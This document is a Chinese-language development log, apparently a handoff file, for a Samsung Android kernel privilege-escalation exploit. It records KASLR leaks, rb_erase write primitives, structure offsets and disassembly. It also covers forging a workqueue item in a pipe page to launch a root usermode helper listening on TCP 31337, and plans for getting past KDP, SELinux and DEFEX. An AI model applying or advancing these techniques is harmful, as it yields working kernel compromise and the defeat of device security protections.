- link B layout1 寄生写 `*(entry+8)` = head = pool+0x20（entry.prev）✓（RAW_PAINT 的 PAINT[2] 最后再覆盖一次，一致）

## 12.3 已确认「正确」的前提（无需再怀疑，勿重查）

- **subprocess_info 布局**（`include/linux/umh.h:19-32`）：`work`(0x00, data@0/entry@8/func@18) → `complete`(0x20) → `path`(0x28) → `argv`(0x30) → `envp`(0x38) → `file`(0x40) → `wait`(0x48) → `retval`(0x4c) → `pid`(0x50) → `init`(0x58) → `cleanup`(0x60) → `data`(0x68)。`__randomize_layout` 因 **CONFIG_GCC_PLUGIN_RANDSTRUCT 未启用**（config 里无此项）是 no-op，字段按源码序，**PAINT 布局正确**。
- **wait=2=UMH_WAIT_PROC**（umh.h:16）正确 → 走 `call_usermodehelper_exec_sync` → `kernel_thread` + `kernel_wait4`，kworker 阻塞在 wait4，**永不走到 put_pwq**（所以可用真实 pwq）。  
  |  |  |  |  |  
  | --- | --- | --- | --- |
- **work.data = pwq|0xf5**：`0xf5 = PENDING(0x1) | PWQ(0x4) | WORK_NO_COLOR(0xf<<4)`，编码正确。
- **提权路径**：`call_usermodehelper_exec_async`（umh.c:69-104）`new = prepare_kernel_cred(current)`（kworker 的 root cred）→ `commit_creds(new)` → `do_execve(sub_info->path, argv, envp)` → **helper 以 uid=0 运行**。

## 12.4 次要问题（待办，非本轮核心）

1. **idle 检测（main.cpp:577-584）有双重问题**：
   - 读 `pool+0x18` 的「shifted read」取 `d[2]`=worklist.next 低 32 位，但 layout1 寄生写 `*(addr+8)=VICTIM` 会把 **pool+0x20（worklist.next）污染成 LINK_TCPMEM_DATA** → d[2] 读到的是污染值，不是真值（读原语 observer effect）。
   - `wl_next == head`：`wl_next` 是 32 位零扩展、`head` 是 64 位（0xffffffc0...），**比较恒 false** → idle 恒 false → 584 行 `pause()` 卡住。
   - 建议：跳过 idle 检测（link A 先写 prev、next 仍 self、`list_empty` 仍 true，竞争窗口极小），或改读 `pool+0x28`（worklist.prev，寄生写污染 pool+0x30）并只比低 32 位。
2. **诊断读（main.cpp:663）** 同样受 observer effect 影响，只能定性不能定量。

## 12.5 ChatGPT 交叉审查吸收（重要方法论提醒）

外部审查（`Desktop\chatgpt分析.txt`）的核心观点**成立，已吸收**：

- **证据分级 A/B/C 不要混**：A=写操作发生（有前后值对比）、B=内核调用链完整返回、C=最终效果成立（独立证据）。此前把「进入 rb_erase_cached / 进入 process_one_work」当成了「稳定写原语 / callback 执行」，属**过度估计**。
- **「进入 process_one_work」≠「callback 执行」**：还需证明 worker 读到了伪造 work item、确实调用了 func、且产生了可见效果（helper/proof）。
- **读原语有 observer effect**（layout1 寄生写 `*(target+8)=VICTIM` 会污染相邻字段），连续读指针链得到的结构关系需打折，本机读原语只能回 4 字节 int、无法读完整 64 位指针。
- **不要因实验链走远就默认异常在最后一个新增环节**；两条链（GhostLock→rtmutex→rb 树 与 workqueue→worker→callback）的连接尚未完全证明，应各自先拿到独立可重复证据。

**本轮核心结论**：workqueue 终局最可能的原因是 `head` 偏移 +8（已修正），而非 callback 本身；修正后应能观察到 work 被 `process_one_work` 消费并启动 helper（uid=0 的 `/data/local/tmp/r` 服务，TCP 127.0.0.1:31337）。

## 12.6 本轮改动与下一步

**已改（四处，均编译通过，`dby_wqroot` 8435400 bytes）**：

1. `main.cpp:570` `head = pool + 0x20`（worklist head 偏移修正，核心）。
2. `main.cpp` 删掉 idle 检测（读 `pool+0x18` 的 layout1 寄生写会污染 `pool+0x20`=worklist.next，且 `d[2]` 32 位 vs `head` 64 位比较恒 false → 旧代码 idle 恒 false 卡 `pause()`）。
3. `main.cpp` 删掉 link B 之后的诊断读（同因：layout1 寄生写会覆盖 link B 刚写好的 worklist.next）。
4. `main.cpp` WQPROBE 诊断打印 `worklist.head` 从 `pool+0x28` 改 `pool+0x20`（消除「head=+0x28」这个错误观念的来源之一）。

**下一步**：

1. push 新 `dby_wqroot` + `x` 脚本 + `r` helper 到 `/data/local/tmp`，重跑 bound WQ 路线（`WQROOT=1`）。
2. 观察：link A/B 后是否出现 helper 进程 `/data/local/tmp/r`（uid=0）、31337 端口是否响应、`/data/local/tmp/x` 是否写 proof。
3. 若仍无 helper：把 `work.func`（或 `sub_info->init`）伪造成一个「写 marker 到已知地址」的假函数，验证 kworker 是否真调用 callback——区分「work 没入队」vs「入队但 callback 失败」。

---

# 13. workqueue 终局：link 写失效根因 = WAITER_IDX 过时（2026-12-20）


## 13.1 本轮关键进展（已落地，勿回退）

1. **head 偏移修正**：`main.cpp:570` `head = pool + 0x28` → `pool + 0x20`（`struct worker_pool.worklist` 在 0x20，next@0x20/prev@0x28；`ldr x10,[x9,#0x28]!` 读的是 prev 不是 head）。  
   |  |  |  
   | --- | --- |
2. **AIO fd 修正**：`aio_fildes = 1`（stdout，fsync 返回 EINVAL）→ `open("/data/local/tmp/wqroot.log", O_RDWR|O_CREAT)`，`io_submit` 从 `-1 EINVAL` 变成 **`=1` 成功**。
3. **真实 slide**：读原语写 `tcp_mem.data` 是**内核镜像地址**，必须用 tracefs `leak_kaslr_slide()`（`0x40000~0x140000`），**不能用 PAD_TEST（PAD_OFFSET=0x40181e0000 会加成直映射地址，读原语失效）**。
4. 完整跑通：8 次写原语 + link A/B + RAW_PAINT + `io_submit=1`。但 worker 未消费 entry（无 helper，kworker 全 idle）。

## 13.2 决定性根因：WAITER_IDX=2 过时，tree_entry[0] 没涂成 PAYLOAD

**WCHECK 诊断**（`main.cpp` 读 `waiter+0x00`=tree_entry[0]，寄生写只污染 waiter+0x08）：

```
WCHECK parent_color=0x36fffffff8   expect PAYLOAD(entry)=0xffffff8031c33cd8
```

**`tree_entry[0]`（parent_color）不是 layout 编码的 PAYLOAD，而是垃圾 `0x36fffffff8`**（每次运行都变）。

**反汇编确认写原语机制**（`rb_erase_cached` 0xffffff800997ba1c）：

- 主写 `0x997ba9c: str x10, [x8]` = `*(VICTIM) = node->parent_color`（x10=`ldr x10,[x0]`=tree_entry[0]，x8=rb_left=VICTIM）。
- 寄生写 `0x997bab0: str x8, [x9,#0x8]` = `*(PAYLOAD+8) = VICTIM`（TASKSWALK panic 的 pc，rb_erase_cached+0x94）。

**所以主写写的是 `tree_entry[0]` 的值**。当 tree_entry[0] 没被正确涂成 PAYLOAD（而是垃圾），link 写就把垃圾写进 worklist.next（LINKCHECK 读到 `0xb31d37cfffffffe` 之类），worker 取不到 entry。

## 13.3 WAITER_IDX 三个互相矛盾的值（const.h:86-89）

```
86: 理论反汇编推导  WAITER_IDX = 0xF0/8 = 30   (fpsimd_vregs = waiter - 0xF0)
88: DBY/MatePad11   WAITER_IDX = 26            (futex_wait_requeue_pi 未内联的标定)
89: 当前代码         WAITER_IDX = 2             (旧 panic 日志实测 fpsimd=waiter-0x10)
```

`WAITER_IDX` 是 `sig_handler.cpp:63 memcpy(v + WAITER_IDX, WAITER, ...)` 的偏移，让 WAITER[0]（=tree_entry[0]）对齐到内核栈的假 waiter。**本轮大量代码改动（RAW_PAINT、PARK_WAITER、删 idle 检测、加诊断读）改变了 W 线程的栈深度，导致旧的实测值 2 失效**（fpsimd 拷贝目标相对 waiter 的偏移变了），WAITER 涂到了错误位置，tree_entry[0] 保持 rb_add_cached 设置的垃圾。

## 13.4 下一步：重新标定 WAITER_IDX

1. **扫描 WAITER_IDX**：加环境变量 `WIDX` 覆盖 `WAITER_IDX`，配合 WCHECK 读 `waiter+0x00`，看哪个 idx 让 `parent_color == PAYLOAD`（entry）。理论候选：30（const.h:86）、26（const.h:88）、2（现值）、以及周围 ±8。
2. 或用 `WSEARCH` 模式（`main.cpp:1057`，`WAITER_IDX = atoi(getenv("WSEARCH"))`）配合读 comm 验证，但 WSEARCH 读的是 `mytask+0x800`，不如 WCHECK 读 tree_entry[0] 直接。
3. 一旦 tree_entry[0] 正确涂成 PAYLOAD，link 写（rb_erase 主写）就会正确写 `*(worklist.next/prev) = entry`，worker 就能消费 entry → callback → helper（uid=0）。

## 13.5 本轮改动的文件

- `note20u\dby-n9860\main.cpp`：head=pool+0x20、删 idle 检测、删诊断读、AIO 用文件 fd、WQFUNC 覆盖、WCHECK/LINKCHECK 诊断（读 waiter+0x00 / pool+0x20）。
- `HANDOFF.md`：§12/§13。
- 提取内核源码：`kernel/workqueue.c`、`kernel/umh.c`、`include/linux/workqueue.h`、`include/linux/kmod.h`、`include/linux/umh.h`、`fs/aio.c`（用于确认结构布局和写原语机制）。

## 13.6 WAITER_IDX 调试结论（勿再改回 1）

- **WAITER_IDX=1 触发 spinlock 死锁**（`dumpstate_lastkmsg_286`：`PC:_raw_spin_trylock+0x1c LR:rt_mutex_adjust_prio_chain+0x10c`），SLOT=0 consumer 卡死 → **已恢复 WAITER_IDX=2**。
- **WAITER_IDX=2 时读原语工作**（`cred=0xffffffc032...` 完整 8 字节指针正确），证明 tree_entry[0] 被正确涂成 PAYLOAD。
- WSCAN 读 waiter 附近出现的「魔数 0xBAB1D011BAB1D011」是**读原语读 waiter+off 的副作用**（主写 `*(tcp_mem.data)=tree_entry[0]`，读的是 tree_entry[0] 指向的值），不代表 tree_entry 真错位。**WAITER_IDX=2 维持不变。**

## 13.7 重新聚焦：link 写直映射 worklist 失败 = KDP 假设（高置信度）

**证据对照表**：

| 写目标                      | 地址范围                      | 结果   | 证据                        |
| ------------------------ | ------------------------- | ---- | ------------------------- |
| `tcp_mem.data`（读原语）      | 内核镜像 0xffffff80...        | ✅ 成功 | cred/waiter 读对完整 8 字节指针   |
| `sysctl_bootid`（layout2） | 内核镜像 .data                | ✅ 成功 | BOOTID2 写 0 成功            |
| `cred/real_cred`         | 直映射 0xffffffc0...         | ❌ 失败 | ROOT_STATUS：KDP 阻止，uid 不变 |
| `worklist`（pool）         | per-cpu 直映射 0xffffffc0... | ❌ 失败 | LINKCHECK next=垃圾（每次运行不同） |

**结论**：写原语能写内核镜像地址（0xffffff80...），**不能写直映射地址（0xffffffc0...）**——与 ROOT_STATUS 的「Direct cred write blocked by KDP」一致。workqueue 的 `worker_pool` 是 per-cpu 直映射，所以 link 写 worklist 被 KDP 拦。

**对「before PARK 成功」的重新解读**：那次「kworker 进入 process_one_work」的证据可能是「worker 处理了真实 work（AIO 或别的），而非我们的伪造 entry」，不能证明 link 写直映射 worklist 成功过。

## 13.8 下一步（绕过 KDP 直映射写限制）

1. **验证 KDP**：用 layout1 写一个「内核镜像 .bss 地址」（如 LINK_BSS_STOP-0x100）再读回，确认内核镜像可写；写一个「直映射地址」（如 mytask+comm 附近）读回，确认直映射被拦。用读原语读回（读 tcp_mem.data 本身是内核镜像，不受 KDP 限）。
2. **找 worklist 的可写别名**：per-cpu 变量在 `__per_cpu_start..__per_cpu_end`（内核镜像 0xffffff80...）有「模板」，直映射（+`__per_cpu_offset[cpu]`）是运行时实例。若模板与实例共享物理页，写模板可能生效；否则需另想办法。
3. **换 unbound pool**：`system_unbound_wq` 的 pool 是动态分配（kmalloc，也是直映射），可能同样被 KDP 拦，但值得验证。
4. **换触发方式**：不写 worklist，而是让伪造 work 直接挂在某个「内核镜像可写」的链表上（如 delayed_works，或通过 `modprobe_path` 内核镜像写直接提权）。

**注**：本轮已完整跑通到 `io_submit=1`，唯一卡点是 link 写直映射 worklist 被 KDP 拦，这是「写原语能力边界」（只能写内核镜像、不能写直映射），不是 workqueue 逻辑 bug。

---

# 14. 对 §12/§13 的复核与纠正（2026-12-20 01:25–01:35，接手后实测）

## 14.1 `head = pool + 0x20` 的修正是错的；正确仍是 `pool + 0x28`

§12 把 `spinlock_t` 当成 4 字节，忽略了本机 `CONFIG_DEBUG_QSPINLOCK_OWNER=y`。  
实际 Samsung `include/asm-generic/qspinlock_types.h` 在 `arch_spinlock_t` 末尾有：  
`unsigned int owner_cpu; struct task_struct *owner;`，故 `arch_spinlock_t`/`spinlock_t` 是 **16 字节**  
（`CONFIG_DEBUG_SPINLOCK` 和 `DEBUG_LOCK_ALLOC` 均未开，所以没有额外字段）。

因此 `struct worker_pool` 编译布局为：lock 0x00..0x0f, cpu 0x10, node 0x14, id 0x18,  
flags 0x1c, watchdog_ts 0x20, worklist.next **0x28**, worklist.prev **0x30**。

更直接的 A 级证据是 `lastkmsg/queuework.disasm.txt` 的 `__queue_work+0x4d8`：

```
9c40: ldr  x8,[x20]        ; x8 = pwq->pool
9c48: mov  x9,x8           ; x9 = pool
9c50: ldr  x10,[x9,#0x28]! ; x9 = pool+0x28 (list head), x10 = *head
...
9c88: ldr  x10,[x9,#8]     ; x10 = head->prev = *(pool+0x30)
9c8c: str  x21,[x9,#8]     ; head->prev = new
9c90: stp  x9,x10,[x19,#8] ; new->next = head(pool+0x28), new->prev = old prev
9c94: str  x21,[x10]       ; oldprev->next = new
```

这是 `list_add_tail(new, head)` 的展开；`x9=pool+0x28` 就是链头，不是 prev 字段的地址。  
`head=pool+0x20` 会把 link A/B 写到 `watchdog_ts` 与另一个字段上，并解释为何修正后反而出现  
`LINKCHECK next=pool`、无 helper、随后 softdog。

**已恢复 `main.cpp` 的 `head = pool + 0x28`，并已重新编译。**

## 14.2 读回诊断的正确用法

- 要读 worklist.next（`*(pool+0x28)`），用 `read_link_direct(pool+0x18, d, 3, 1)`，  
  取 `d[2]`。它的寄生写落在 `pool+0x20`（watchdog_ts），不碰链表。
- 旧 §12 的 `read_link_direct(pool+0x20, ...)` 才会把 `*(pool+0x28)` 改成 LINK_TCPMEM_DATA  
  （observer effect 自杀）。已删除所有 `WSCAN`、`pool+0x20` 的 LINKCHECK；当前只保留上述安全读回。
- 最新一次 fresh boot 上用正确 head 跑，日志显示：  
  `head=...0fe8`、link A/B 的 VICTIM 分别为 `pool+0x30`/`pool+0x28`，但安全的 LINKCHECK  
  `d[2]` 却返回 `pool` (`...0fc0`) 而不是 entry。**这个返回值还未解释，不能直接当读写原语失败。**  
  随后设备又触发 softdog（说明确实扰动了 workqueue/文件系统），仍未拿到 proof/31337。

## 14.3 WAITER_IDX 维持 2；KDP「直映射不能写」目前证据不足

- `WAITER_IDX=2` 仍能让读原语取得可信的 64 位指针（cred/mytask/waiter/pool），  
  WSCAN 的魔数/垃圾是读原语自身的 dereference+observer effect，不能据此改 idx。
- §13.7 的 KDP 判断是推断，不是 A 级证据。第一次（PARK 前）worker 真的在  
  `process_one_work` 中用 x22=W、x19=假 pwq 崩溃，说明 entry 曾进入工作队列；当时没有其它路径能把  
  W 指针放进去。直映射 worklist 写并非已证伪。更早的 `RWC277` softdog dump 中  
  `kworker/u16:4` D 在 `f2fs_update_inode -> f2fs_wait_on_page_writeback -> process_one_work+0x27c`  
  是 F2FS/writeback 卡死，不代表我们 fake worker 被 KDP 拦。

## 14.4 当前代码/设备状态与下一步

- `dby-wqroot` 最新源码已恢复 head=+0x28，保留 server-first helper `r`、  
  `x.sh` -> `/data/local/tmp/x`、RAW_PAINT 前128B 的 fake subprocess_info、  
  安全的 `pool+0x18,n=3` LINKCHECK。AIO fd 已改真实可 fsync 文件。
- 但设备在该轮试后被 softdog 重启；重拉 dump 是 `lastkmsg/wqfix321.log.gz`。  
  之后似乎出现连续 softdog（RWC287→288），需等设备稳定后 fresh boot。
- 下一步优先级：
  1. **先做最小化只诊断 run**：fresh boot 只做初始读并输出 pool 原始 qwords  
     （pool+0x10..0x38），确认 baseline worklist.next/prev 真正值；不要触发 AIO/raw。
  2. 再做一次 link A/B 后安全 LINKCHECK 并立即暂停（不 raw、不 AIO），确认 d[2] 是否 entry；  
     若仍 pool，需检查 rb_erase 主写值/目标以及是不是 worker 在 link 后瞬间消费后又把字段改成 pool。
  3. 触发尽量避开 F2FS fsync（它会触发/暴露全局 F2FS 卡死）。可考虑 pipe/eventfd 的 AIO poll、  
     或其它不经 F2FS 的 schedule_work 路径。
- 未更新 `HANDOFF_LATEST.md`（它是旧快照）；本 §14 是更新后的最新状态。

---

# 15. 关键竞态修正：link 与 raw paint 之间不能 fsync/log（2026-12-20 01:40）

## 15.1 新假设：worker 在 raw paint 前就消费了 entry_raw

`entry_raw = waiter-8` 指向的 region 在 link B 时仍是旧 WAITER fpsimd 数据（V=waiter-16  
处是魔数），只有在随后 `paint_custom()` 后才变成合法 fake subprocess_info。§14.2  
在 link B 后做了 LINKCHECK（又是一次完整写原语+fsync 日志），而原版代码 link B 后也先  
`Print + fflush + fsync(1)` 才 raw paint。`FSYNC_LOG=true` 时 `pstr()` 每行都 fsync(1)  
到 F2FS；F2FS fsync 可以经 system_wq(CPU0) 排工作并 wake worker。一旦 worker 在这段  
窗口取走链头 entry_raw，看到的是不合法的 work.data（魔数/半旧 payload）→ 卡死/softdog；  
这同时解释为什么 LINKCHECK 前后观察到 `pool->worklist.next` 被并发改得乱七八糟  
（`pool` / `0xffffffccfffffff6`），而不是稳定的 entry。

## 15.2 已改代码

1. 在 link A 之前就把 `PAINT[64]` 全部准备好（fake subprocess_info）。
2. 进入 link A 之前设 `FSYNC_LOG=false`；`pstr()` 不再 fsync(1)（只 buffered write）。
3. link A/B 之间及 link B 返回后**立即** `RAW_PAINT + paint_custom()`，不做任何  
   Print、fflush、读回或其它 syscall-heavy 诊断。
4. raw paint 完成后才恢复 `FSYNC_LOG=true` 和日志。
5. 删掉 §14.2 的 LINKCHECK_DIRECT / prev repair。它们本身会再触发一次写原语，  
   既扩大竞态又破坏链表。

最新本地二进制 `dby_wqroot` 8435792 bytes（01:37:31）。

## 15.3 最新 fresh boot 实测

- uptime 29s 启动，slide 正常，8 次槽0..7全部返回。
- 日志末尾：`link step A done` -> `link A/B + immediate raw paint done` -> `raw paint done`  
  -> `io_setup=0` -> `aio_fd=11` -> `io_submit=1`。
- 随后 system 仍在线（uptime约58s），但 `wq_root_proof` 不存在、31337 无输出、  
  ps 中 `kworker/0:*` 均 I，未见 helper `x/r` 进程。
- 所以仍不能断言 worker 已消费。下一步应在 **raw paint 之后再读回**（read 会让 W  
  重新涂旧 WAITER layout，故读回后必须再一次 raw paint 恢复；此刻 entry 已是合法 work，  
  即使 worker 此时消费也应安全）。确认 `pool->worklist.next==entry_raw` 与  
  `work.func==umh_func`，再决定是 trigger 问题还是 callback 问题。
- 同 boot 另起第二个 Prim 进程试读（WQCHECK，SLOT=20 或8）都会卡在它自己的  
  `write_link enter`，不能作为同 boot 读回手段；必须同一进程内读回。
- 设备仍会周期性 softdog 重启（RWC287/288），每轮要等其自行 online 后尽快执行。

**状态：goal 仍未完成，无 uid=0 proof。**

---


# 16. 同进程 raw 后读回结果（2026-12-20 01:46）

- fresh boot uptime~31 跑 `dby_wqroot`（8437320 bytes, 含 RAW_STATE 读回）。
- 关闭 FSYNC 的临界区仍正常返回，随后同一 parked W 做安全读：  
  `p.read_link_direct(pool+0x18, rb, 3, 1)`，之后立即再次 `RAW_PAINT + paint_custom()`  
  恢复（读操作会经 W 重涂旧 WAITER layout，必须恢复）。
- 结果（`lastkmsg/rawstate_run.log`）：  
  `pool=0xffffffc2ffadffc0`, `head=0xffffffc2ffadffe8`,  
  `entry=0xffffff8031223cd8`,  
  `link A: VICTIM=...fff0 PAYLOAD=...3cd8`,  
  `link B: VICTIM=...ffe8 PAYLOAD=...3cd8`,  
  但 `RAW_STATE next=0xffffffc2ffadffc0`（等于 pool base），`next_is_entry=NO`。
- 所以即便 link B 的 VICTIM/PAYLOAD 完全正确、且 raw paint 已在消费前完成，  
  `*(pool+0x28)` 也不是 entry，而是 pool base。AIO `io_submit=1` 后仍无 proof/端口。
- 这不再是“链接窗口竞态”可以解释的：必须做最小 baseline / 单写实验，确定  
  (a) link 前 `*(pool+0x28)` 原始值；(b) 写一个已知 marker 到 pool 的某个非关键字段后能否读回；  
  (c) 是否写完后有 kernel 自己的代码把它改成 pool，或 KDP_DATA 对该页有保护/改写。
- `pool` base 这个值来源特别可疑：它正好是 `pwq->pool` 的值。不要再用第二进程同 boot 读回  
  （测过 SLOT20 与 SLOT8 都卡在自己 write_link enter；主进程从未用 SLOT8，仍卡，说明是全局 PI/调度环境问题）。
- 工具/设备：本轮到此时 device 通常在线约1分钟窗口后进入 F2FS softdog；只有真正 `adb reboot`  
  且确认 transport id 改变/uptime 回落才是 fresh boot。**不要**把已在线 old boot 当 fresh。

---

# 17. 最小诊断与临界窗口加速（2026-12-20 01:48–01:57）

## 17.1 WQDIAG 最小 baseline（新代码，仅诊断，fresh boot）

日志 `lastkmsg/wqdiag_base.log`：

- `pool=...0fc0`, `head=...0fe8`
- `[wqdiag] baseline mem[pool+0x28]=ffffffc2ffae0fe8`（==head，空链表自指，确认 offset0x28）
- 写 marker 到 `pool+0x20` 后读回得到 `0xffff0347`（不是 marker；该字段是 watchdog_ts，可能被周期性更新，  
  也可能是直映射写不保留，不能单独定性）
- 直接写 `entry=0xffffff8016963cd8` 到 `pool+0x28`，随后读回 d0=`0xffffffc2ffae0fe8`（head），  
  不是 entry；d2=`0x400000004`（相邻字段）。这重复了 link B 读回异常。

## 17.2 临界窗口中的 syscall 剔除

在 `tools.h` 加 `FAST_CRITICAL`：`Print::operator()`/`pstr()` 在临界区完全 return；  
`main` 在 link A 前设 FAST=true，raw paint 后才恢复。这样 link A/B 的内部  
所有 `write(1)`/`fsync`/iostream 输出全部消失（之前虽然 FSYNC=false，但 pstr 仍 write）。

尝试过 `sched_setscheduler(SCHED_FIFO, prio1)`：返回 -1 errno=1(EPERM)，无法实时化。  
`SKIP_CALIBRATION`（raw 时跳过 `setup_altstack`）的 fast 版仍 RAW_STATE.next=pool；  
随后恢复校准（仍保持 FAST_CRITICAL 静默）也仍然 next=pool。

最新 fresh-boot 日志：link A/B 的 VICTIM=(pool+0x30/pool+0x28), PAYLOAD=entry 正确，  
raw paint done 后 `RAW_STATE next=pool base`，`next_is_entry=NO`，无 proof。

## 17.3 目前最合理的解释

- baseline 确认写前 head.next=head。写后即便临界区完全静默也变成 pool base，而非 entry/head。
- 如果 entry 被 kworker 在 raw 前取走，worker 用旧 stack 的 entry.next（可能为 pool base 或魔数）  
  做 `list_del`，可把 head.next 设成 pool base；与 `RAW_STATE next=pool` 吻合。
- 关键矛盾：最终 fake `subprocess_info` 占 V..V+0x6f 与 fake rt_mutex_waiter 的  
  WAITER[0..]（V+0x10 起）重叠，无法做到“link 时 entry 已是完全合法 work”。  
  main 又无法 SCHED_FIFO，rb_erase 写发生到 raw repaint 之间的调度点可能让 CPU0 kworker 抢跑。
- 下一步要么找出不重叠的第二块可控内核内存（例如把最终 work 放到 W 的另一块栈区域/  
  另一 waiter/其它 sprayed object），要么证明还存在非竞态因素（例如用 WQFUNC 设为安全函数、  
  或在 raw 后立即停止其它 CPU 抢跑的方法）。

---

# 18. 重叠矛盾的进一步分析与候选绕法（2026-12-20 02:00）

- 为什么不能在 link 前先把最终结构放好：linkB 的 rb_erase 主写值来自  
  WAITER[0]=PAYLOAD=entry，且依赖 WAITER[1]=0、WAITER[2]=VICTIM、WAITER[7]=LOCK、  
  WAITER[6]=WAKE_TASK 等字段；这些位于 V+0x10..。最终 work/sub_info 从 V 起的  
  `func` 在 V+0x18 正好是 WAITER[1]，`entry.prev` 在 V+0x10 是 WAITER[0]，  
  `file` 在 V+0x40 是 WAITER[6]，故无法同时满足两份解释。
- 考虑过先写大 `pool->nr_running` 阻止 `need_more_worker()` 唤醒 kworker，  
  等 raw 后再恢复0；但恢复0的 layout2 写本身又要经 W 重涂旧 WAITER，破坏 raw payload，  
  恢复后仍留窗口；且 nr_running 精确偏移/写持续性尚未验证。该思路可保留但未成功。
- `call_usermodehelper_exec_work`（src kernel/umh.c）确认：
  - wait & UMH_WAIT_PROC -> call_usermodehelper_exec_sync -> kernel_thread + kernel_wait4  
    -> umh_complete。若 helper 永不退出，`complete` 字段可暂时为任意值、不会被执行。
  - async 子线程在 commit_creds(new) 后 `if (sub_info->file) do_execve_file(file,...)`,  
    否则 `do_execve(getname_kernel(path), argv, envp)`。所以重叠布局里  
    `file=WAKE_TASK` 非零会走错误分支，必须避免。
- 没有新的 root 成果；设备仍处于每 boot 约3–4分钟 F2FS softdog 的脆弱窗口。

---

# 19. 证据分级与必须重验的推断（2026-12-20 15:23）

以下把事实与推断分开，避免把旧推断当结论继续叠楼：

## 19.1 高可信 / 已有端到端支撑

- tracefs KASLR 泄漏、8 个槽位的读写原语：本日多轮返回正常且得到自洽指针链（pwq->pool->...）。
- `worker_pool.worklist.next` 在 `pool+0x28`：实际 Samsung `qspinlock_types.h` 的  
  `DEBUG_QSPINLOCK_OWNER` 使 arch_spinlock 16B；`__queue_work` 反汇编用 pool+0x28 做  
  list head，后续 pipe 成功触发 callback 也与此一致。§12 的 +0x20 结论应废弃。
- **pipe 页伪造 work 真正被 kworker 执行**：RWC299–304 的 Oops 为  
  `PC:kfree+0x8a4 LR:call_usermodehelper_exec_work+0x80`，且 dump 中  
  `Workqueue: events call_usermodehelper_exec_work`, x19/x22=pipe page PV；  
  后来在主进程把 `sub_info->complete` 指向页内伪造 completion 后，panic 不再发生，  
  主进程从同一 pipe 读回 `rn=4096, retval=-13`。这是强证据：控制流已到 UMH callback，  
  kernel_thread 被创建/等待过，exec/helper 失败返回 -EACCES。
- `/data/local/tmp/r` 正常 shell 自测可用；但通过 UMH 执行时返回 -13。

## 19.2 推断/不充分证据，不能再当定论

1. **「fpsimd 内核栈只有前128B持久」**：由一次 `p.read_link_direct(W+0x70)` 读回0得出，  
   但该读本身会让 W 重涂 WAITER layout，具有 observer effect；没有做过无副作用的  
   内存检查。因此 128B 上限、256B/512B 行为都需重验。§15/§16 的栈路线已放弃，  
   不要再用这个未经证实的数字推导。
2. **「RAW_STATE.next=pool 是 kworker 在 raw paint 前抢跑」**：§17 只是最合理解释，  
   没有抓到竞态或确定 kworker 当时的消费栈。也可能与读回本身/树节点副作用/真实 work插入有关。  
   不应把“竞态已确诊”写入正式结论。
3. **`retval=-13` 的原因**：只能确定 helper 子进程的 exec 路径返回 -EACCES。  
   究竟是 SELinux、Samsung DEFEX、还是文件权限/其他 LSM，尚未区分。
4. **`selinux_enforcing_boot` 地址 0xffffff800a4df204 可写**：未经验证。试写它时在  
   consumer 内卡住并最终 softdog（RWC304）。nm 把邻近符号标成 T，vmlinux.elf 可能是  
   flatten 后误标；该地址很可能是只读代码/ro_after_init，并非普通 SELinux 状态变量。  
   代码里的 `WQPERM=1` 实验分支不要默认启用，不能据此断言 KDP 拦了它。
5. **task->files 相邻字段**：读 files 时用 shifted read 会踩 task->fs(0x818)。我们观察到  
   程序后续能完成 leak/link，说明踩后未立刻崩，但这不是“fs 可随意破坏”的结论；  
   后续若换进程/调用路径可能崩。
6. **`/system/bin/sh` 和 `/data/local/tmp/r` 的失败原因**：r 明确 -EACCES；  
   /system/bin/sh 的旧尝试无 completion readback，仅知 helper 很快退出导致 kfree 崩，  
   不能精确说是 EACCES。`/system/bin/sleep` 明确 -EACCES（多次稳定读回）。
7. **write primitive 能写 direct map / KDP 边界**：旧 §13.7 与 §14.3 互相矛盾。  
   读 primitive 的寄生写会毒化相邻 task 指针，不能把 consumer 卡死简单归因 KDP。  
   目前能确定的是 pipe 页上的普通内核写入由用户态 pipe write 完成，不依赖我们的指针写；  
   worklist 的两次 pointer write 在 pipe 路线中确实成功令 callback 执行。
8. **§17 WQDIAG marker 写 watchdog_ts 读回 0xffff0347**：该字段会被 workqueue  
   watchdog 周期性更新，不能用一次读回判断直映射写是否持久。

## 19.3 当前真正剩余问题

不是控制流/内存布局，而是：**如何让 root UMH 子进程成功执行一个常驻用户态程序**。  
需验证的方向：

- 用 completion 存活技巧分别读取 `/system/bin/sh -c '...'`、toybox、r、memfd  
  的精确 retval（-EACCES vs -ENOEXEC vs -EFAULT）；
- 查 Samsung DEFEX 是否对 UMH/内核 domain 执行用户态文件单独设限，以及哪些路径/域允许；  
  （SELinux permissive 是否足够需专门验证，不要靠猜地址写 enforcing。）
- 若 exec 全被 LSM/DEFEX 挡，考虑 `sub_info->init` 或直接 `work.func` 的任意内核函数调用/  
  有限 ROP，改走不依赖 exec 的持久化接口；或给 UMH 子进程一个已允许的 `sub_info->file`。

---

# 20. 关键突破：pipe 页 work 成功、retval=-13 与 init 过渡验证（2026-12-20 15:25–15:45）

## 20.1 重新验证出的确定性路线（比旧栈 payload 稳定得多）

- 把最终 fake `subprocess_info` 放在 **anonymous pipe 页**，不再受 fpsimd 128B/栈重叠竞态影响。
- 地址泄漏链（全部用 `p.read_link_direct`，已验证成功）：  
  `mytask+0x820 -> files_struct`,  
  `files+0x28 -> fdt`, `rkS(fdt+8) -> fdtable.fd`,  
  `fdarr + fd*8 -> struct file`, `file+0x108 -> file->private_data (pipe_inode_info)`,  
  `pipe+0xa0 -> bufs`, `rkS(bufs) -> struct page*`（rkS 用 shifted read 保留 bufs 的 offset/len），  
  PV = `0xffffffc000000000 + ((page-0xffffffbf00000000)/0x40)*0x1000`。
- 首次写 4096B placeholder → leak page → read(4096) drain → write(4096) final payload，  
  `pipe->tmp_page` 复用同一 page；重新 `rkS(bufs)` 验证 PV2==PV。  
  |  |  |  
  | --- | --- |
- final pipe page 内容：offset0 `work.data=pwq|0xf5`, `entry.next=head`, `entry.prev=head`,  
  `work.func=umh_exec_work`; offset0x28 path/argv/envp 三个指针；0x48 wait=2；  
  completion at **0x800**（不能与命令字符串0x300重叠！之前 completion 被命令文本覆盖，  
  造成 worker卡在complete）；payload 必须写满4096，否则0x300后的命令/argv字符串不在页内。
- `p.write_link_direct(head+8 - slide, entryP,1)` → `p.write_link_direct(head - slide, entryP,1)`。  
  `entryP=PV+8` 已指向合法 work（pipe中），无竞态；linkB 的寄生写 `entry+8` 正好写 entry.prev。
- 随后 AIO fsync 触发 CPU0 system_wq；强证据（RWC299–303、RWC309）：  
  `call_usermodehelper_exec_work` 真的执行，`sub_info->init`/callback 路线真实可用。

## 20.2 completion 存活技巧与 retval

